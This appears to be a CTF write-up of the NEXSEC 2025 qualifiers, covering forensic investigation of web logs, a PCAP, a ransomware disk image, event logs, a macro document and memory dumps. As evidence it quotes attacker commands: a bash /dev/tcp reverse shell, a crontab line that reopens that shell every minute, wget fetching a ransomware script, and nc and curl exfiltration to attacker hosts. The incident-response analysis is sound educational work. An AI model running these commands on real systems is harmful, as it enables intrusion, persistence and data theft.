---
title: "NEXSEC 2025: Qualifiers"
description: "The challenges I solved in the NEXSEC 2025 qualifiers: web logs and a PCAP, a ransomware disk image, a brute-forced server, and malware hidden in a Word document."
slug: nexsec-2025-qualifiers
date: 2025-12-16T05:00:00Z
image: breadcrumbs-crontab.png
license: CC BY 4.0
categories:
  - NEXSEC 2025
tags:
  - Forensics
  - Incident Response
  - Malware Analysis
  - Log Analysis
  - PCAP
  - FTK Imager
draft: false
---

I played the NEXSEC 2025 qualifiers with team **PERISAI Beta**, together with Jerit3787
and Mynz. We went on to finish 3rd in the finals.

This page has the challenges I solved, under the names **m0nt3r** and **m0nst3r**. It is
an edited version of my part of our
[team writeup](https://ctf.danplace.tech/posts/nexsec-2025-qualifiers/), which also covers
the challenges my teammates solved.

| Challenge | Type | Solved by |
|---|---|---|
| [Breadcrumbs](#breadcrumbs) | Web logs and PCAP | Me |
| [Classic](#classic) | Linux server triage | Me |
| [Oh My Files](#oh-my-files) | Ransomware disk image | Me and Mynz |
| [Security Incident](#security-incident) | Windows event logs | Me |
| [Rembayung](#rembayung) | Malicious Word document | Me |
| [Here's the dump, Q1](#heres-the-dump-q1) | Deleted malware | Me |
| [MEMOIR, Q9](#memoir-q9) | Memory image | Me (Q1 to Q8 are in the team writeup) |

## Breadcrumbs

A company received a job application that was really an attack. We had to follow the
attacker through the web logs, then through a network capture.

### Part 1: the web log

**Q1. What is the attacker's IP address?**

I searched `access.log` with PowerShell's `Select-String` for signs of path traversal,
SQL injection and command injection. One IP was running commands through a PHP file:

```text
192.168.21.102 - - [13/Dec/2025:02:16:10 +0800] "GET /uploads/resume_aiman.pdf.php?cmd=whoami HTTP/1.1" 200 224
192.168.21.102 - - [13/Dec/2025:02:17:13 +0800] "GET /uploads/resume_aiman.pdf.php?cmd=id HTTP/1.1" 200 269
192.168.21.102 - - [13/Dec/2025:02:18:12 +0800] "GET /uploads/resume_aiman.pdf.php?cmd=uname%20-a HTTP/1.1" 200 386
```

Flag: `nexsec25{192.168.21.102}`

**Q2. What is the full name of the malicious file?**

The same lines show it. The file uses a double extension, so it looks like a PDF resume
but runs as PHP.

Flag: `nexsec25{resume_aiman.pdf.php}`

**Q3. When was it uploaded?**

I filtered the log to the attacker's IP. Just before the first command, there is a POST to
the application form:

```text
192.168.21.102 - - [13/Dec/2025:02:13:37 +0800] "POST /submit.php HTTP/1.1" 200 1218
```

Flag: `nexsec25{13/Dec/2025:02:13:37 +0800}`

**Q4. What was the first command?**

In time order, the first one is `whoami` at 02:16:10.

Flag: `nexsec25{whoami}`

**Q5. Which IP and port did the attacker plan to connect back to?**

The attacker checked which tools were available, then sent this command (shown here after
URL decoding):

```bash
bash -c 'bash -i >& /dev/tcp/172.16.23.13/4444 0>&1'
```

It is a reverse shell to 172.16.23.13 on port 4444.

Flag: `nexsec25{172.16.23.13:4444}`

### Part 2: the PCAP

**Q6. What was the first command in the reverse shell?**

In Wireshark, the TCP conversations showed many connections to port 4444. TCP stream 17
was the first reverse shell session.

![TCP stream 17: the first reverse shell session](breadcrumbs-first-shell.png)

Flag: `nexsec25{cat /etc/os-release}`

**Q7. Which user was the attacker running as?**

The prompt in the same stream shows `www-data@server`. That is the default Apache user on
Ubuntu and Debian.

Flag: `nexsec25{www-data}`

**Q8. Which directory did the shell start in?**

The prompt shows this too. The shell started in the folder where the webshell was uploaded.

Flag: `nexsec25{/var/www/html/uploads}`

**Q9. Which password hash file did the attacker fail to read?**

![The attacker is denied access to /etc/shadow](breadcrumbs-shadow.png)

Flag: `nexsec25{/etc/shadow}`

**Q10. What command searched for SUID binaries?**

![The SUID search and its results](breadcrumbs-suid.png)

SUID binaries run with their owner's rights, so attackers look for them to get root.

Flag: `nexsec25{find / -perm -4000 -type f 2>/dev/null}`

**Q11. What command was used for persistence?**

![The attacker adds a cron job](breadcrumbs-crontab.png)

It adds a cron job that opens a new reverse shell every minute. This also explains why the
capture had so many connections to port 4444.

Flag: `nexsec25{(crontab -l 2>/dev/null; echo "* * * * * /bin/bash -c 'bash -i >& /dev/tcp/172.16.23.13/4444 0>&1'") | crontab -}`

**Q12. What command listed the network connections in the second session?**

The second session is TCP stream 23.

![The ss command in TCP stream 23](breadcrumbs-ss.png)

Flag: `nexsec25{ss -tulpn}`

**Q13. Whose home directory did the attacker try to open?**

![The attacker tries to read the sysadmin home folder and SSH key](breadcrumbs-sysadmin.png)

The attacker also tried to read that user's SSH key.

Flag: `nexsec25{sysadmin}`

## Classic

We were given triage files from a compromised Linux server.

**Q1. Which service gave the attacker access?**

I started with the failed logins in `last-btmp.txt`. There were hundreds of failed SSH
logins on different usernames.

![Failed SSH logins, all from the same IP](classic-btmp.png)

Then `last-wtmp.txt` showed a successful login:

```text
centos pts/0 Sat Dec 13 09:17:17 2025 - Sat Dec 13 09:34:45 2025 (00:17) 100.96.0.2
```

Flag: `nexsec25{SSH}`

**Q2. Which IP did the attacker use?**

The failed logins and the successful login both came from the same IP.

Flag: `nexsec25{100.96.0.2}`

**Q3. What command downloaded the malicious file?**

The user's command history was inside an archive in the triage files:

```bash
tar -xzOf hidden-user-home-dir.tar.gz home/centos/.bash_history
```

![The attacker's commands in .bash_history](classic-bash-history.png)

The attacker used `wget` to download `init.sh`, the ransomware script, then made it
executable and ran it.

Flag: `nexsec25{wget --limit-rate=1k http://192.168.8.11:8080/init.sh}`

**Q4. Which directory did the ransomware hit first?**

The history shows the script running on `/home/centos/data_production/`, and a
`RANSOM_NOTE.txt` in that folder right after. The `document` folder came later.

Flag: `nexsec25{/home/centos/data_production/}`

**Q5. Which tool sent files out?**

![Two files are sent out with netcat](classic-netcat.png)

Flag: `nexsec25{nc}`

**Q6. Which file was sent first?**

The first `nc` command in the same history sends the maintenance notes. The second sends
`Nexsec2025_System_Service_Config.conf`.

Flag: `nexsec25{Nexsec2025_Operational_Maintenance_Notes.txt}`

**Q7. What was the process ID of the transfer?**

I searched the saved `ss -anepo` output for netcat. One connection goes from the server to
the attacker at 192.168.8.11:8888, with `pid=9169`.

![The netcat connection with its process ID](classic-ss-pid.png)

Flag: `nexsec25{9169}`

## Oh My Files

*Solved with Mynz.*

A user's files were encrypted by ransomware, and we were given an image of their disk.

**Q1. What is the SHA256 of the disk image?**

```powershell
Get-FileHash -Path .\FAKHRIWORKSTATION_20251211.E01 -Algorithm SHA256
```

Flag: `nexsec25{C8F31718462337B4CC8218C2CA301CA9CA6122CCA71C708757F38788533CA076}`

**Q2. What extension does the ransomware add?**

I opened the image in FTK Imager and found the folder of the user, Fakhri.

![Fakhri's user folder in the disk image](files-user-folder.png)

The files in Documents end with `.lock`. There is also a note named
`!!! DECRYPT_YOUR_FILES !!!.txt`.

![Encrypted files and the ransom note in Documents](files-lock-extension.png)

Flag: `nexsec25{.lock}`

**Q3. What is the SHA256 of the deleted archive?**

A deleted file is often still in the Recycle Bin, so I looked there for an archive. There
was one large `.rar` file.

![The deleted RAR file in the Recycle Bin](files-recycle-bin.png)

I exported it, took its hash with `Get-FileHash`, and searched for the hash on VirusTotal.
It was flagged as malicious.

Flag: `nexsec25{cfaa2ce425e2f472618323dcbceb2e3fc013100919a8dbf545bf15b4c45dae8f}`

**Q4. Which CVE was used to deliver the ransomware?**

VirusTotal tags the file with the CVE, a path traversal bug in WinRAR.

![VirusTotal result for the RAR file, tagged cve-2025-8088](files-virustotal.png)

Flag: `nexsec25{cve-2025-8088}`

**Q5. Which MITRE ATT&CK technique matches the persistence?**

I read an [article about this CVE](https://www.anomali.com/blog/anomali-cyber-watch-winrar-malware-erlang-otp-exploitation-charon-ransomware)
that lists related techniques, then compared them on the MITRE ATT&CK website. The archive
drops a file into the Windows Startup folder, so it runs when the user logs in. That is
**T1547.001: Registry Run Keys / Startup Folder**.

![The MITRE ATT&CK description of T1547.001](files-mitre.png)

Flag: `nexsec25{T1547.001}`

**Q6. Where was the ransomware dropped?**

Q5 pointed me to the Startup folder. The ransomware was there, named `svchost.exe` to look
like a Windows file.

Flag: `nexsec25{C:\Users\Fakhri\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\svchost.exe}`

**Q7. What cipher does it use?**

The file is a Python program packed with PyInstaller, so I unpacked it:

```bash
python pyinstxtractor.py EXTRACTED_svchost.exe
```

It was built with Python 3.13, which is hard to decompile. Instead, I loaded the bytecode
with Python's `marshal` module and listed the function names:

```python
import marshal

f = open('svchost.pyc', 'rb')
f.read(16)  # skip the header
code = marshal.load(f)

print('Functions:', [c.co_name for c in code.co_consts if hasattr(c, 'co_code')])
```

The list included `gen_key`, `xor_encrypt`, `save_registry` and `encrypt_file`, so the
cipher is XOR.

Flag: `nexsec25{XOR}`

**Q8. Where are the keys stored?**

The constants inside `save_registry` include `HKEY_CURRENT_USER` and
`Software\ShadowCrypt\Keys`. To check, I exported Fakhri's `NTUSER.DAT` with FTK Imager,
loaded it as a hive in `regedit`, and opened that path.

Flag: `nexsec25{HKEY_CURRENT_USER\Software\ShadowCrypt\Keys}`

**Q9. Recover the encrypted document.**

The registry had a key for `BigClient_Proposal_2025.docx`. It looks like an MD5 hash (32
characters) with the year 2025 added at the end:

```text
d39316995b8fdc7ccbd7662b44bb374c2025
```

XOR with the same key undoes itself, so I used that value to decrypt the file:

```python
key = "d39316995b8fdc7ccbd7662b44bb374c2025".encode()

with open("BigClient_Proposal_2025.docx.lock", "rb") as f:
    data = f.read()

decrypted = bytes(b ^ key[i % len(key)] for i, b in enumerate(data))

with open("BigClient_Proposal_2025_DECRYPTED.docx", "wb") as f:
    f.write(decrypted)
```

![The decrypted document, with the flag on the first line](files-decrypted.png)

Flag: `nexsec2025{sh4d0w_crypt_m4st3r_2025}`

**Q10. Which two strings stop it from encrypting its own notes?**

I used `marshal` again, this time to print the string constants in `main`. `DECRYPT` and
`RANSOM` stood out, because they come before the constants used for handling files.

Flag: `nexsec25{DECRYPT_RANSOM}`

## Security Incident

We had to find when an attacker got into a Windows server, and which account they used.

Two event IDs matter here: **4625** is a failed logon and **4624** is a successful one.

I first listed the failed logons in `security.evtx`. Many came from 100.96.0.32, trying
usernames such as `webadmin`, `user` and `amin`. A list of failures does not show when the
attacker got in, so I put both event types on one timeline:

```powershell
Get-WinEvent -Path .\security.evtx -MaxEvents 100 |
  Where-Object { $_.Id -eq 4624 -or $_.Id -eq 4625 } |
  ForEach-Object {
    $xml = [xml]$_.ToXml()
    $props = $xml.Event.EventData.Data | ForEach-Object {
      [PSCustomObject]@{ Name = $_.Name; Value = $_.'#text' }
    }
    [PSCustomObject]@{
      Time    = $_.TimeCreated.ToString('MM/dd/yyyy hh:mm:sstt')
      EventId = $_.Id
      User    = ($props | Where-Object { $_.Name -eq 'TargetUserName' }).Value
      IP      = ($props | Where-Object { $_.Name -eq 'IpAddress' }).Value
    }
  } | Sort-Object Time | Format-Table -AutoSize
```

![Failed logons for webadmin, then a success at 12:35:23PM](security-logons.png)

After a run of failures from the same IP, `webadmin` logs in successfully at 12:35:23PM.

Flag: `nexsec25{12/13/2025_12:35:23PM_webadmin}`

## Rembayung

An employee received a suspicious email with an invitation to a restaurant opening. The
attachment was a Word document with macros (`.docm`).

**Q1. Where is the payload hidden?**

A `.docm` file is really a ZIP archive, so I extracted it and listed the files by size. One
stood out: `docProps/core.xml` was 20,510 bytes. It only holds the document's details, so it
is normally a few hundred bytes.

Inside, the `<dc:description>` field held a very long base64 string.

![The base64 string inside the description field](rembayung-core-xml.png)

I decoded it with Python:

```python
import base64
import re

with open('extracted/docProps/core.xml', 'r', encoding='utf-8') as f:
    content = f.read()

match = re.search(r'<dc:description>(.*?)</dc:description>', content, re.DOTALL)
decoded = base64.b64decode(match.group(1).strip())

print(decoded[:2], len(decoded))

with open('payload.exe', 'wb') as f:
    f.write(decoded)
```

The result was 14,848 bytes and started with `MZ`, which means it is a Windows program.

Flag: `nexsec25{description}`

**Q2. What is the SHA256 of the malware?**

```powershell
Get-FileHash -Algorithm SHA256 .\payload.exe
```

Flag: `nexsec25{ca9e35196f04dca67275784a8bd05b9c4e7058721204ccd5eef38244b954e1c3}`

## Here's the dump, Q1

A user downloaded a suspicious file, and it was deleted afterwards. We had to find its SHA1
hash without having the file.

1. **Prefetch** had an entry named `A.EXE-04BF3E92.pf`, so a program called `A.exe` had run.
2. **The MFT** had no record of it, which fits with the file being deleted.
3. **Windows Defender logs** and the **BITS database** had nothing useful.
4. **Amcache** had the answer. Windows keeps details there about programs that have run, even
   after the file is gone.

```text
FileId            : 0000a86dfbc01e9f834ed18b3e7bfc183d1381a5aac4
LowerCaseLongPath : c:\users\alina\downloads\a.exe
Size              : 1953450 bytes
BinaryType        : pe32_i386
```

The `FileId` is four zeros followed by the SHA1 hash, so I removed the zeros.

Flag: `nexsec25{A86DFBC01E9F834ED18B3E7BFC183D1381A5AAC4}`

## MEMOIR, Q9

**What was the name of the archive the attacker stole?**

Earlier questions had already identified the backdoor, `team.exe`, as process 3368. I dumped
its memory with Volatility 3:

```bash
python vol.py -f memdump.mem windows.memmap --pid 3368 --dump
```

Then I searched the dump for the PowerShell command that makes ZIP files:

```powershell
Select-String -Path "pid.3368.dmp" -Pattern "Compress-Archive" -Context 3,3 | Select-Object -First 5
```

```text
Compress-Archive -Path C:\Users\azman\Documents -DestinationPath C:\Users\azman\AppData\Local\Temp\Documents.zip
```

To check that it really left the machine, I searched for upload commands too, and found one
sending the file to the attacker's server (address changed so it can't be clicked):

```text
curl -F "file=@C:\Users\azman\AppData\Local\Temp\Documents.zip" hxxp://188.166.181[.]254/upload
```

Flag: `NEXSEC25{Documents.zip}`

## Takeaways

- **Deleted does not mean gone.** Amcache, Prefetch and the Recycle Bin each kept evidence of
  files that had been removed.
- **Put failures and successes on one timeline.** That is where you see the moment a brute
  force works.
- **Look for what is the wrong size.** A 20 KB metadata file gave away the hidden malware.
- **You don't always need to decompile.** Function names and constants were enough to
  understand the ransomware and get the document back.

---

*Adapted from the
[PERISAI Beta team writeup](https://ctf.danplace.tech/posts/nexsec-2025-qualifiers/) by
Jerit3787, Mynz and mont3r, licensed under
[CC BY 4.0](https://creativecommons.org/licenses/by/4.0/). I shortened and reworded my parts.*
